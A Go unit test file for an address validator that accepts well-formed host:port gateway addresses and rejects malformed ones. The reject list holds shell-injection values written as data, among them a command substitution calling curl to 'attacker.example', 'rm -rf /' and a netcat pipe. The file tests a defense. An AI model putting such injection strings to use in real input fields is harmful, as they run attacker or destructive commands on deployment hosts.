package models

import (
	"strings"
	"testing"
)

func TestNewDirectAddress_Accepts(t *testing.T) {
	cases := []struct {
		address string
		host    string
		port    int
	}{
		{"gateway.internal:8443", "gateway.internal", 8443},
		{"gateway-1.corp.example.com:8443", "gateway-1.corp.example.com", 8443},
		{"10.0.4.7:8443", "10.0.4.7", 8443},
		{"[fd00::1]:8443", "fd00::1", 8443},
		{"localhost:8443", "localhost", 8443},
		{"gw.internal.:8443", "gw.internal.", 8443},
		{"gw.internal:1", "gw.internal", 1},
		{"gw.internal:65535", "gw.internal", 65535},
	}
	for _, tc := range cases {
		got, err := NewDirectAddress(tc.address)
		if err != nil {
			t.Errorf("NewDirectAddress(%q) error: %v", tc.address, err)
			continue
		}
		if got.Host() != tc.host || got.Port() != tc.port {
			t.Errorf("NewDirectAddress(%q) = %s:%d, want %s:%d", tc.address, got.Host(), got.Port(), tc.host, tc.port)
		}
	}
}

func TestNewDirectAddress_Rejects(t *testing.T) {
	// The shell-unsafe hosts reach copy-and-run deploy commands.
	for _, address := range []string{
		"$(curl${IFS}attacker.example).x:8443", "foo$(curl${IFS}evil):8443", "foo`id`:8443", "$(id):8443",
		"gw;rm -rf /:8443", "gw&&curl x:8443", "gw|nc x 1:8443",
		"-leading.example.com:8443", "trailing-.example.com:8443", "under_score.example.com:8443",
		"gateway.internal", "gw.internal:0", "gw.internal:99999", ":8443", "gw.internal:8443/x", "gw.internal:8443?a=b",
	} {
		if _, err := NewDirectAddress(address); err == nil {
			t.Errorf("NewDirectAddress(%q) accepted, want an error", address)
		}
	}
}

func TestNewDirectAddress_NeverEchoesTheAddress(t *testing.T) {
	_, err := NewDirectAddress("user:hunter2@example.com:8443")
	if err == nil {
		t.Fatal("want an error")
	}
	if err.Error() == "" || strings.Contains(err.Error(), "hunter2") {
		t.Errorf("error %q must be non-empty and must not echo the address", err.Error())
	}
}
